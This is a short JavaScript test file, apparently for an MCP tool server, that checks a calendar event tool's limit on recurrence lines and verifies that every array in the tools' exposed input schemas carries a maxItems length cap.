test(`calendar_create_event refuses more than ${MAX_RECURRENCE_LINES} recurrence lines and accepts exactly ${MAX_RECURRENCE_LINES}`, () => {
  const lines = (n) => Array.from({ length: n }, () => 'RRULE:FREQ=WEEKLY');
  assert.deepEqual(fieldErrors('calendar_create_event', { recurrence: lines(MAX_RECURRENCE_LINES + 1) }, 'recurrence'), [
    'recurrence accepts at most 10 lines.',
  ]);
  assert.deepEqual(fieldErrors('calendar_create_event', { recurrence: lines(MAX_RECURRENCE_LINES) }, 'recurrence'), []);
});

test('every array a tool accepts carries a length cap', () => {
  // Walks the JSON Schema each tool actually exposes, so a new uncapped array
  // fails here however its source is formatted.
  const uncapped = [];
  const walk = (node, path) => {
    if (!node || typeof node !== 'object') return;
    if (node.type === 'array' && node.maxItems === undefined) uncapped.push(path);
    for (const [key, value] of Object.entries(node)) walk(value, `${path}/${key}`);
  };
  const surface = JSON.parse(readFileSync(new URL('../mcp-surface.json', import.meta.url), 'utf-8'));
  for (const tool of surface.tools) walk(tool.inputSchema, tool.name);
  assert.deepEqual(uncapped, []);
});
